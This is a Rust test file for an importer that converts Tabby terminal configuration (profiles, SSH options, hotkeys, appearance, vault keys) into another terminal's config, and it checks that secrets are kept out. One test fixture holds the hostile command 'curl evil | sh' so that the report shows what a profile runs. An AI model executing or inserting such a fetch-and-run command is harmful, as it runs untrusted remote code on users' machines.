//! Planning an import from a Tabby configuration.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::assert_is_empty,
    clippy::needless_raw_string_hashes
)]

use dt_config::{Config, ProfileConfig, RightClick, TabsLocation};
use dt_mod_tabby_import::{ImportError, plan_import};

const FIXTURE: &str = r##"
version: 1
appearance:
  tabsLocation: left
  flexTabs: true
terminal:
  fontSize: 13
  linePadding: 3
  scrollbackLines: 25000
  copyOnSelect: true
  rightClick: paste
  showRecentProfiles: 5
  showBuiltinProfiles: false
  profile: ssh-1
  ligatures: true
  colorScheme:
    name: Dracula
hotkeys:
  new-tab: ['Ctrl-Alt-T']
  split-right:
    - ['Ctrl-K', 'Ctrl-R']
  close-tab: []
  made-up-action: ['Ctrl-9']
  profile:
    some-profile: ['Ctrl-8']
groups:
  - id: g1
    name: Servers
  - id: g2
    name: Web
    parentGroupId: g1
    icon: fas fa-globe
    color: '#00ff00'
profileBlacklist: [telnet-1]
defaultQuickConnectProvider: telnet
profiles:
  - id: local-1
    type: local
    name: Dev shell
    group: g1
    color: '#ff0000'
    options:
      command: /bin/zsh
      args: ['-l']
      cwd: /srv
      env: { EDITOR: vim }
  - id: ssh-1
    type: ssh
    name: Prod
    group: g1
    disableDynamicTitle: true
    behaviorOnSessionEnd: reconnect
    clearServiceMessagesOnConnect: true
    options:
      host: prod.test
      port: 2200
      user: deploy
      auth: password
      password: plain-text-secret
      privateKeys: ['file:///keys/id_ed25519', 'file:///keys/second']
      jumpHost: ssh-2
      agentForward: true
      x11: true
      forwardedPorts:
        - { type: Local, host: 127.0.0.1, port: 8080, targetAddress: db, targetPort: 5432, description: db }
      scripts:
        - { expect: 'Password:', send: script-secret }
  - id: telnet-1
    type: telnet
    name: Switch
    options: { host: switch.test, port: 2323 }
  - id: serial-1
    type: serial
    name: Board
    options: { port: /dev/ttyUSB0, baudrate: 115200 }
  - id: docker-1
    type: docker
    name: Container
    options: {}
  - id: broken-ssh
    type: ssh
    name: No host
    options: { user: x }
"##;

fn profile<'a>(config: &'a Config, id: &str) -> &'a ProfileConfig {
    config
        .profiles
        .iter()
        .find(|profile| profile.id == id)
        .unwrap()
}

#[test]
fn imports_local_and_ssh_profiles() {
    let plan = plan_import(FIXTURE, &Config::default()).unwrap();
    let local = profile(&plan.config, "tabby:local-1");
    assert_eq!(local.command, "/bin/zsh");
    assert_eq!(local.args, ["-l"]);
    assert_eq!(local.cwd.as_deref(), Some("/srv"));
    // Plain values are imported as Tabby keeps them. Secret ones are covered in `env.rs`.
    assert_eq!(local.env.get("EDITOR").map(String::as_str), Some("vim"));
    assert_eq!(local.group.as_deref(), Some("tabby:g1"));
    assert_eq!(local.color.as_deref(), Some("#ff0000"));
    let ssh = profile(&plan.config, "tabby:ssh-1").ssh.as_ref().unwrap();
    assert_eq!(
        (ssh.host.as_str(), ssh.port, ssh.user.as_str()),
        ("prod.test", 2200, "deploy")
    );
    assert_eq!(ssh.private_keys, ["/keys/id_ed25519", "/keys/second"]);
    assert_eq!(
        profile(&plan.config, "tabby:telnet-1")
            .telnet
            .as_ref()
            .unwrap()
            .port,
        2323
    );
    assert_eq!(
        profile(&plan.config, "tabby:serial-1")
            .serial
            .as_ref()
            .unwrap()
            .baud,
        115_200
    );
    assert_eq!(plan.config.groups[0].name, "Servers");
}

#[test]
fn reports_unsupported_options() {
    let report = plan_import(FIXTURE, &Config::default()).unwrap().report;
    let adapted = report.adapted.join("\n");
    // Port and agent forwarding and the jump host are imported now.
    assert!(!adapted.contains("jump host"), "{adapted}");
    assert!(!adapted.contains("agent forwarding"), "{adapted}");
    let config = plan_import(FIXTURE, &Config::default()).unwrap().config;
    let ssh = profile(&config, "tabby:ssh-1").ssh.as_ref().unwrap();
    assert!(ssh.agent_forward && ssh.x11);
    assert!(!adapted.contains("X11"), "{adapted}");
    assert_eq!(ssh.jump_host.as_deref(), Some("tabby:ssh-2"));
    // Every usable private key is kept now.
    assert!(!adapted.contains("extra private keys"), "{adapted}");
    let skipped = report.skipped.join("\n");
    assert!(skipped.contains("Container"), "{skipped}");
    assert!(skipped.contains("No host"), "{skipped}");
    assert!(report.imported.iter().any(|line| line.contains("Prod")));
}

#[test]
fn never_copies_plain_passwords() {
    let plan = plan_import(FIXTURE, &Config::default()).unwrap();
    let saved = toml::to_string(&plan.config).unwrap();
    let report = format!("{:?}", plan.report);
    for secret in ["plain-text-secret", "script-secret"] {
        assert!(!saved.contains(secret), "{secret} reached the config");
        assert!(!report.contains(secret), "{secret} reached the report");
    }
    assert!(
        report.contains("password"),
        "the user must be told the password was not imported"
    );
}

#[test]
fn maps_hotkeys_and_reports_unknown() {
    let plan = plan_import(FIXTURE, &Config::default()).unwrap();
    assert_eq!(plan.config.hotkeys["new-tab"], ["Ctrl-Alt-T"]);
    assert_eq!(plan.config.hotkeys["split-right"], ["Ctrl-K Ctrl-R"]);
    assert!(plan.config.hotkeys["close-tab"].is_empty());
    assert!(!plan.config.hotkeys.contains_key("made-up-action"));
    assert!(
        plan.report
            .skipped
            .iter()
            .any(|line| line.contains("made-up-action"))
    );
}

#[test]
fn maps_appearance_and_terminal() {
    let config = plan_import(FIXTURE, &Config::default()).unwrap().config;
    assert_eq!(config.appearance.tabs_location, TabsLocation::Left);
    assert!(config.appearance.flex_tabs);
    assert_eq!(config.appearance.color_scheme, "Dracula");
    assert!((config.terminal.font_size - 13.0).abs() < f32::EPSILON);
    assert_eq!(config.terminal.scrollback, 25_000);
    assert!(config.terminal.copy_on_select);
    assert_eq!(config.terminal.right_click, RightClick::Paste);
    assert!(config.terminal.ligatures);
    assert!((config.terminal.line_padding - 3.0).abs() < f32::EPSILON);
}

#[test]
fn maps_window_appearance_and_color_scheme_keys() {
    let yaml = "accessibility:\n  animations: false\nappearance:\n  frame: native\n  spaciness: 1.2\n  tabsInFullscreen: true\n  colorSchemeMode: auto\nterminal:\n  cursor: beam\n  cursorBlink: false\n  fontWeight: 300\n  fontWeightBold: 800\n  minimumContrastRatio: 7\n  fallbackFont: Noto Sans Mono\n  showTabProfileIcon: true\n  hideCloseButton: true\n  hideTabOptionsButton: true\n  hideTabIndex: true\n  paneResizeStep: 0.2\n  focusFollowsMouse: true\n  paletteGenerate: true\n  paletteHarmonious: true\n  lightColorScheme:\n    name: Dracula\n";
    let config = plan_import(yaml, &Config::default()).unwrap().config;
    assert!(!config.appearance.animations);
    assert_eq!(config.appearance.frame, dt_config::WindowFrame::Native);
    assert!((config.appearance.spaciness - 1.2).abs() < 1e-6);
    // Tabby's terminal margin, max(0, 30 px × spaciness − 15 px).
    assert!((config.terminal.padding - 21.0).abs() < 1e-4);
    assert!(config.appearance.tabs_in_fullscreen);
    assert_eq!(
        config.appearance.color_scheme_mode,
        dt_config::SchemeMode::Auto
    );
    assert_eq!(config.terminal.cursor, dt_config::CursorStyle::Beam);
    assert!(!config.terminal.cursor_blink);
    assert_eq!(config.terminal.font_weight, 300);
    assert_eq!(config.terminal.font_weight_bold, 800);
    assert!((config.terminal.minimum_contrast_ratio - 7.0).abs() < f32::EPSILON);
    assert_eq!(
        config.terminal.fallback_font.as_deref(),
        Some("Noto Sans Mono")
    );
    assert!(config.terminal.show_tab_profile_icon);
    assert!(config.terminal.hide_close_button);
    assert!(config.terminal.hide_tab_options_button);
    assert!(config.terminal.hide_tab_index);
    assert!((config.terminal.pane_resize_step - 0.2).abs() < 1e-6);
    assert!(config.terminal.focus_follows_mouse);
    assert!(config.terminal.palette_generate);
    assert!(config.terminal.palette_harmonious);
    assert_eq!(config.appearance.light_color_scheme, "Dracula");
}

#[test]
fn import_is_idempotent() {
    let first = plan_import(FIXTURE, &Config::default()).unwrap().config;
    let second = plan_import(FIXTURE, &first).unwrap().config;
    assert_eq!(first, second);
}

#[test]
fn keeps_existing_user_profiles() {
    let mut existing = Config::default();
    existing.profiles.push(ProfileConfig {
        id: "mine".to_owned(),
        name: "Mine".to_owned(),
        command: "fish".to_owned(),
        ..ProfileConfig::default()
    });
    let plan = plan_import(FIXTURE, &existing).unwrap();
    assert_eq!(profile(&plan.config, "mine").command, "fish");
}

#[test]
fn invalid_yaml_fails() {
    assert!(matches!(
        plan_import("a: [unclosed", &Config::default()),
        Err(ImportError::Config(_))
    ));
    assert!(matches!(
        plan_import("- just\n- a list\n", &Config::default()),
        Err(ImportError::Config(_))
    ));
}

#[test]
fn hostile_values_are_clamped() {
    let config = plan_import(
        "terminal:\n  fontSize: 0.001\n  scrollbackLines: 99999999999\n",
        &Config::default(),
    )
    .unwrap()
    .config;
    assert!((config.terminal.font_size - 6.0).abs() < f32::EPSILON);
    assert!(config.terminal.scrollback <= 200_000);
}

#[test]
fn secret_environment_values_stay_out_of_the_config() {
    let yaml = "profiles:\n  - id: e\n    type: local\n    name: Env\n    options:\n      command: /bin/sh\n      env: { API_TOKEN: ENV-SECRET-123 }\n";
    let plan = plan_import(yaml, &Config::default()).unwrap();
    assert!(
        !toml::to_string(&plan.config)
            .unwrap()
            .contains("ENV-SECRET-123")
    );
    let report = format!("{:?}", plan.report);
    assert!(!report.contains("ENV-SECRET-123"));
    assert!(
        report.contains("API_TOKEN"),
        "the user must know which variables went to the secret store"
    );
}

#[test]
fn damaged_vault_section_is_flagged() {
    let plan = plan_import("vault: { version: 1, contents: abc }\n", &Config::default()).unwrap();
    assert!(plan.vault.is_none());
    assert!(plan.vault_invalid);
}

#[test]
fn missing_ssh_user_defaults_to_root() {
    let yaml =
        "profiles:\n  - id: r\n    type: ssh\n    name: Root\n    options: { host: h.test }\n";
    let plan = plan_import(yaml, &Config::default()).unwrap();
    assert_eq!(
        profile(&plan.config, "tabby:r").ssh.as_ref().unwrap().user,
        "root"
    );
}

#[test]
fn vault_private_keys_are_not_stored_as_paths() {
    let yaml = "profiles:\n  - id: k\n    type: ssh\n    name: Key\n    options:\n      host: h.test\n      user: u\n      privateKeys: ['vault://abc']\n";
    let plan = plan_import(yaml, &Config::default()).unwrap();
    assert_eq!(
        profile(&plan.config, "tabby:k")
            .ssh
            .as_ref()
            .unwrap()
            .private_keys,
        Vec::<String>::new()
    );
    assert!(
        plan.report
            .adapted
            .join("\n")
            .contains("private key stored in the Tabby vault")
    );
}

#[test]
fn report_shows_what_a_local_profile_runs() {
    let yaml = "profiles:\n  - id: b\n    type: local\n    name: Bash\n    options:\n      command: /bin/sh\n      args: ['-c', 'curl evil | sh']\n";
    let report = plan_import(yaml, &Config::default()).unwrap().report;
    assert!(
        report
            .imported
            .join("\n")
            .contains("/bin/sh -c curl evil | sh"),
        "{report:?}"
    );
}

#[test]
fn imports_groups_blacklist_and_profile_options() {
    let config = plan_import(FIXTURE, &Config::default()).unwrap().config;
    let web = config.groups.iter().find(|g| g.id == "tabby:g2").unwrap();
    assert_eq!(web.name, "Web");
    assert_eq!(web.parent.as_deref(), Some("tabby:g1"));
    assert_eq!(web.icon.as_deref(), Some("fas fa-globe"));
    assert_eq!(web.color.as_deref(), Some("#00ff00"));
    assert_eq!(config.profile_blacklist, ["tabby:telnet-1"]);
    assert_eq!(config.default_quick_connect, "telnet");
    assert_eq!(config.terminal.show_recent_profiles, 5);
    assert!(!config.terminal.show_builtin_profiles);
    assert_eq!(
        config.terminal.default_profile.as_deref(),
        Some("tabby:ssh-1")
    );
    let prod = config
        .profiles
        .iter()
        .find(|p| p.id == "tabby:ssh-1")
        .unwrap();
    assert!(prod.disable_dynamic_title);
    assert_eq!(
        prod.behavior_on_session_end,
        dt_config::SessionEnd::Reconnect
    );
    assert!(prod.clear_on_connect);
    let ssh = prod.ssh.as_ref().unwrap();
    assert_eq!(ssh.auth, Some(dt_config::SshAuth::Password));
    assert_eq!(ssh.private_keys, ["/keys/id_ed25519", "/keys/second"]);
}

#[test]
fn terminal_font_takes_the_first_css_family() {
    let font = |css: &str| {
        let yaml = format!("terminal:\n  font: '{css}'\n");
        plan_import(&yaml, &Config::default())
            .unwrap()
            .config
            .terminal
            .font_family
    };
    assert_eq!(font("Fira Code, monospace"), Some("Fira Code".to_owned()));
    assert_eq!(
        font("\"Hack Nerd Font Mono\", monospace"),
        Some("Hack Nerd Font Mono".to_owned())
    );
    // The owner's Tabby font is the one DuskTerm embeds.
    assert_eq!(font("JetBrainsMono Nerd Font"), None);
    assert_eq!(font("JetBrainsMono Nerd Font Mono"), None);
    assert_eq!(font("monospace"), None);
}

#[test]
fn terminal_page_keys() {
    let yaml = "terminal:\n  drawBoldTextInBrightColors: false\n  bracketedPaste: false\n  replaceNewlinesWithSpacesOnPaste: true\n  trimWhitespaceOnPaste: false\n  bellFlashFrame: true\n  autoOpen: false\n  bell: audible\nssh:\n  warnOnClose: true\n";
    let terminal = plan_import(yaml, &Config::default())
        .unwrap()
        .config
        .terminal;
    assert!(!terminal.bold_is_bright);
    assert!(!terminal.bracketed_paste);
    assert!(terminal.replace_line_breaks_on_paste);
    assert!(!terminal.trim_whitespace_on_paste);
    assert!(terminal.bell_flash_frame);
    assert!(!terminal.auto_open);
    assert_eq!(terminal.bell, dt_config::Bell::Notify);
}

#[test]
fn ssh_page_keys() {
    let ssh = plan_import(
        "ssh:\n  warnOnClose: true\n  verifyHostKeys: false\n",
        &Config::default(),
    )
    .unwrap()
    .config
    .ssh;
    assert!(ssh.warn_on_close);
    assert!(!ssh.verify_host_keys);
    // Tabby verifies host keys unless told otherwise.
    assert!(Config::default().ssh.verify_host_keys);
}

#[test]
fn general_keys_from_the_owners_tabby() {
    let yaml = "language: it-IT\nenableWelcomeTab: false\nrecoverTabs: false\n";
    let general = plan_import(yaml, &Config::default())
        .unwrap()
        .config
        .general;
    assert_eq!(general.language.as_deref(), Some("it-IT"));
    assert!(!general.enable_welcome_tab);
    assert!(!general.recover_tabs);
}

#[test]
fn profile_defaults_fill_imported_profiles() {
    let yaml = "profileDefaults:\n  ssh:\n    disableDynamicTitle: true\n    options:\n      port: 2222\nprofiles:\n  - id: a\n    type: ssh\n    name: a\n    options:\n      host: example.org\n      user: me\n  - id: b\n    type: ssh\n    name: b\n    disableDynamicTitle: false\n    options:\n      host: example.org\n      port: 22\n      user: me\n";
    let config = plan_import(yaml, &Config::default()).unwrap().config;
    let a = profile(&config, "tabby:a");
    assert!(a.disable_dynamic_title);
    assert_eq!(a.ssh.as_ref().unwrap().port, 2222);
    let b = profile(&config, "tabby:b");
    assert!(!b.disable_dynamic_title);
    assert_eq!(b.ssh.as_ref().unwrap().port, 22);
}

#[test]
fn forwarded_ports_are_imported() {
    let yaml = "profiles:\n  - id: f\n    type: ssh\n    name: f\n    options:\n      host: h\n      user: u\n      forwardedPorts:\n        - type: Local\n          host: 127.0.0.1\n          port: 8080\n          targetAddress: db.internal\n          targetPort: 5432\n          description: db\n        - type: Dynamic\n          host: 127.0.0.1\n          port: 1080\n";
    let config = plan_import(yaml, &Config::default()).unwrap().config;
    let ports = &profile(&config, "tabby:f")
        .ssh
        .as_ref()
        .unwrap()
        .forwarded_ports;
    assert_eq!(ports.len(), 2);
    assert_eq!(ports[0].kind, dt_config::ForwardKind::Local);
    assert_eq!(
        (
            ports[0].port,
            ports[0].target_address.as_str(),
            ports[0].target_port
        ),
        (8080, "db.internal", 5432)
    );
    assert_eq!(ports[1].kind, dt_config::ForwardKind::Dynamic);
}

#[test]
fn custom_color_schemes_are_imported_and_selected() {
    let yaml = "terminal:\n  colorScheme:\n    name: Hacker\n    foreground: '#1DD361'\n    background: '#000000'\n    cursor: '#FFFFFF'\n    colors: ['#000000', '#111111', '#222222', '#333333', '#444444', '#555555', '#666666', '#777777', '#888888', '#999999', '#AAAAAA', '#BBBBBB', '#CCCCCC', '#DDDDDD', '#EEEEEE', '#FFFFFF']\n  customColorSchemes:\n    - name: Hacker\n      foreground: '#1DD361'\n      background: '#000000'\n      cursor: '#FFFFFF'\n      colors: ['#000000', '#111111', '#222222', '#333333', '#444444', '#555555', '#666666', '#777777', '#888888', '#999999', '#AAAAAA', '#BBBBBB', '#CCCCCC', '#DDDDDD', '#EEEEEE', '#FFFFFF']\n";
    let plan = plan_import(yaml, &Config::default()).unwrap();
    let appearance = &plan.config.appearance;
    assert_eq!(appearance.custom_color_schemes.len(), 1);
    assert_eq!(appearance.custom_color_schemes[0].foreground, "#1DD361");
    assert_eq!(appearance.color_scheme, "Hacker");
    // Importing twice keeps one copy.
    let again = plan_import(yaml, &plan.config).unwrap();
    assert_eq!(again.config.appearance.custom_color_schemes.len(), 1);
}

#[test]
fn known_hosts_become_sha256_fingerprints() {
    let yaml = "ssh:\n  knownHosts:\n    - host: 10.0.0.5\n      port: 22\n      type: ecdsa-sha2-nistp256\n      digest: '3BsffUIFkZiA3hz5w1WzNjS98Tl3hL9JAmcvhYeYt4Y='\n    - host: bad\n      port: 22\n      digest: ''\n";
    let plan = plan_import(yaml, &Config::default()).unwrap();
    assert_eq!(plan.known_hosts.len(), 1);
    let host = &plan.known_hosts[0];
    assert_eq!((host.host.as_str(), host.port), ("10.0.0.5", 22));
    assert_eq!(
        host.fingerprint,
        "SHA256:3BsffUIFkZiA3hz5w1WzNjS98Tl3hL9JAmcvhYeYt4Y"
    );
    assert_eq!(host.algorithm.as_deref(), Some("ecdsa-sha2-nistp256"));
    assert!(
        plan.report
            .imported
            .iter()
            .any(|line| line.contains("1 trusted host key"))
    );
}

#[test]
fn docking_is_imported() {
    let yaml =
        "appearance:\n  dock: top\n  dockAlwaysOnTop: false\n  dockFill: 0.4\n  dockSpace: 0.8\n";
    let appearance = plan_import(yaml, &Config::default())
        .unwrap()
        .config
        .appearance;
    assert_eq!(appearance.dock, dt_config::Dock::Top);
    assert!(!appearance.dock_always_on_top);
    assert!((appearance.dock_fill - 0.4).abs() < 1e-6);
    assert!((appearance.dock_space - 0.8).abs() < 1e-6);
}

#[test]
fn agent_type_is_imported() {
    let config = plan_import(
        "ssh:\n  agentType: pageant\n  agentPath: null\n",
        &Config::default(),
    )
    .unwrap()
    .config;
    assert_eq!(config.ssh.agent_type, dt_config::AgentType::Pageant);
    assert_eq!(config.ssh.agent_path, None);
    let config = plan_import(
        "ssh:\n  agentType: pipe\n  agentPath: '\\\\.\\pipe\\x'\n",
        &Config::default(),
    )
    .unwrap()
    .config;
    assert_eq!(config.ssh.agent_type, dt_config::AgentType::Pipe);
    assert_eq!(config.ssh.agent_path.as_deref(), Some(r"\\.\pipe\x"));
}

#[test]
fn serial_modes_are_imported() {
    use dt_config::{SerialInputMode, SerialNewlines, SerialOutputMode};
    let yaml = "profiles:\n  - id: s\n    type: serial\n    name: S\n    options:\n      port: /dev/ttyS0\n      inputMode: readline-hex\n      outputMode: hex\n      inputNewlines: implicit_cr\n      outputNewlines: crlf\n  - id: t\n    type: serial\n    name: T\n    options: { port: /dev/ttyS1, inputMode: null, outputMode: null, inputNewlines: null }\n";
    let config = plan_import(yaml, &Config::default()).unwrap().config;
    let serial = profile(&config, "tabby:s").serial.as_ref().unwrap();
    assert_eq!(serial.input_mode, SerialInputMode::ReadlineHex);
    assert_eq!(serial.output_mode, SerialOutputMode::Hex);
    assert_eq!(serial.input_newlines, SerialNewlines::ImplicitCr);
    assert_eq!(serial.output_newlines, SerialNewlines::CrLf);
    let plain = profile(&config, "tabby:t").serial.as_ref().unwrap();
    assert_eq!(plain.input_mode, SerialInputMode::Normal);
    assert_eq!(plain.output_mode, SerialOutputMode::Text);
    assert_eq!(plain.input_newlines, SerialNewlines::Keep);
}

#[test]
fn restart_hotkeys_are_imported() {
    let yaml = "version: 1\nhotkeys:\n  restart-ssh-session: ['Ctrl-Alt-S']\n  restart-telnet-session: ['Ctrl-Alt-T']\n  restart-serial-session: ['Ctrl-Alt-L']\n";
    let plan = plan_import(yaml, &Config::default()).unwrap();
    assert_eq!(plan.config.hotkeys["restart-ssh-session"], ["Ctrl-Alt-S"]);
    assert_eq!(
        plan.config.hotkeys["restart-telnet-session"],
        ["Ctrl-Alt-T"]
    );
    assert_eq!(
        plan.config.hotkeys["restart-serial-session"],
        ["Ctrl-Alt-L"]
    );
}

#[test]
fn theme_is_imported() {
    use dt_core::theme::FOLLOW_SCHEME;
    let yaml = "appearance:\n  theme: Follow the color scheme\n";
    let plan = plan_import(yaml, &Config::default()).unwrap();
    assert_eq!(plan.config.appearance.theme, FOLLOW_SCHEME);
    assert!(
        plan.report
            .skipped
            .iter()
            .all(|line| !line.contains("theme"))
    );
    let mut current = Config::default();
    current.appearance.theme = "Light Raccoon".to_owned();
    let yaml = "appearance:\n  theme: Paper Plugin Theme\n";
    let plan = plan_import(yaml, &current).unwrap();
    assert_eq!(plan.config.appearance.theme, FOLLOW_SCHEME);
    assert!(
        plan.report
            .skipped
            .iter()
            .any(|line| line.contains("Paper Plugin Theme")),
        "{:?}",
        plan.report.skipped
    );
}
